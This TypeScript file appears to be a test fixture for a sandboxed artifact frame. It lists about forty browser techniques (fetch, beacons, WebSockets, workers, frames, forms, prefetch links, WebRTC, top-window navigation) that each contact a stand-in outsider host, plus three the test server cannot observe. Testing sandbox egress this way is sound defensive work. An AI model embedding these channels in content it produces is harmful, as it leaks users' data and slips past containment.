// Ways for artifact code to send something out. Each runs inside the artifact's frame, and gets an address that belongs to an outsider.
// They run as plain functions in the page, so they can use nothing from this file.

export interface Target {
  /** An address of the outsider for this attack only, such as http://a1.outsider.example:1234 */
  url: string;
  /** Where the outsider listens for UDP. */
  udp: string;
}

const RUN: Record<string, (target: Target) => unknown> = {
  "fetch": ({ url }) => fetch(url, { mode: "no-cors" }),
  "XMLHttpRequest": ({ url }) => {
    const x = new XMLHttpRequest();
    x.open("GET", url);
    x.send();
  },
  "a beacon": ({ url }) => navigator.sendBeacon(url, "x"),
  "a WebSocket": ({ url }) => new WebSocket(url.replace("http", "ws")),
  "an EventSource": ({ url }) => new EventSource(url),
  "WebTransport": ({ url }) => new (globalThis as any).WebTransport(url.replace("http:", "https:")),
  "an image": ({ url }) => (new Image().src = url),
  "a script": ({ url }) => document.head.append(Object.assign(document.createElement("script"), { src: url })),
  "a module import": ({ url }) => document.head.append(Object.assign(document.createElement("script"), { type: "module", textContent: `import ${JSON.stringify(url)}` })),
  "a stylesheet": ({ url }) => document.head.append(Object.assign(document.createElement("link"), { rel: "stylesheet", href: url })),
  "a background image": ({ url }) => (document.body.style.backgroundImage = `url(${url})`),
  "a font": ({ url }) => {
    document.head.append(Object.assign(document.createElement("style"), { textContent: `@font-face { font-family: out; src: url(${url}) } body { font-family: out }` }));
    document.body.append("text");
  },
  "a video": ({ url }) => document.body.append(Object.assign(document.createElement("video"), { src: url, autoplay: true })),
  "a frame": ({ url }) => document.body.append(Object.assign(document.createElement("iframe"), { src: url })),
  "a frame with its own code": ({ url }) => document.body.append(Object.assign(document.createElement("iframe"), { srcdoc: `<img src="${url}"><script>fetch("${url}", { mode: "no-cors" })</script>` })),
  "an embedded object": ({ url }) => document.body.append(Object.assign(document.createElement("object"), { data: url })),
  "an embed": ({ url }) => document.body.append(Object.assign(document.createElement("embed"), { src: url })),
  "a worker": ({ url }) => new Worker(URL.createObjectURL(new Blob([`fetch("${url}", { mode: "no-cors" })`], { type: "text/javascript" }))),
  "a WebSocket in a worker": ({ url }) => new Worker(URL.createObjectURL(new Blob([`new WebSocket("${url.replace("http", "ws")}")`]))),
  "a script in a worker": ({ url }) => new Worker(URL.createObjectURL(new Blob([`importScripts("${url}")`]))),
  "a module import in a worker": ({ url }) => new Worker(URL.createObjectURL(new Blob([`import "${url}"`], { type: "text/javascript" })), { type: "module" }),
  "a worker in a worker": ({ url }) =>
    new Worker(URL.createObjectURL(new Blob([`new Worker(URL.createObjectURL(new Blob(['fetch("${url}", { mode: "no-cors" })'])))`]))),
  "a prefetch": ({ url }) => document.head.append(Object.assign(document.createElement("link"), { rel: "prefetch", href: url })),
  "a preload": ({ url }) => document.head.append(Object.assign(document.createElement("link"), { rel: "preload", as: "image", href: url })),
  "an early connection": ({ url }) => document.head.append(Object.assign(document.createElement("link"), { rel: "preconnect", href: url })),
  "a name lookup": ({ url }) => document.head.append(Object.assign(document.createElement("link"), { rel: "dns-prefetch", href: url })),
  "speculation rules": ({ url }) =>
    document.head.append(Object.assign(document.createElement("script"), { type: "speculationrules", textContent: JSON.stringify({ prefetch: [{ source: "list", urls: [url], eagerness: "immediate" }] }) })),
  "a form": ({ url }) => {
    const form = Object.assign(document.createElement("form"), { action: url });
    document.body.append(form);
    form.submit();
  },
  "a new window": ({ url }) => window.open(url),
  "a link to a new window": ({ url }) => Object.assign(document.createElement("a"), { href: url, target: "_blank" }).click(),
  "the page around it": ({ url }) => (window.top!.location.href = url),
  "WebRTC": async ({ udp }) => {
    const connection = new RTCPeerConnection({ iceServers: [{ urls: `stun:${udp}` }] });
    connection.createDataChannel("x");
    await connection.setLocalDescription(await connection.createOffer());
  },
  "WebRTC from a frame inside": async ({ udp }) => {
    const frame = document.createElement("iframe");
    document.body.append(frame);
    const connection = new (frame.contentWindow as any).RTCPeerConnection({ iceServers: [{ urls: `stun:${udp}` }] });
    connection.createDataChannel("x");
    await connection.setLocalDescription(await connection.createOffer());
  },
  "a refresh": ({ url }) => document.head.append(Object.assign(document.createElement("meta"), { httpEquiv: "refresh", content: `0; url=${url}` })),
  "a link": ({ url }) => Object.assign(document.createElement("a"), { href: url }).click(),
  "going to another address": ({ url }) => (location.href = url),
};

/** The test server cannot see these, even from a page with no protection. A pass says nothing about them. */
const UNPROVEN = ["a name lookup", "an early connection", "speculation rules"];

export const ATTACKS = Object.fromEntries(Object.entries(RUN).map(([name, run]) => [name, { run, unproven: UNPROVEN.includes(name) }]));
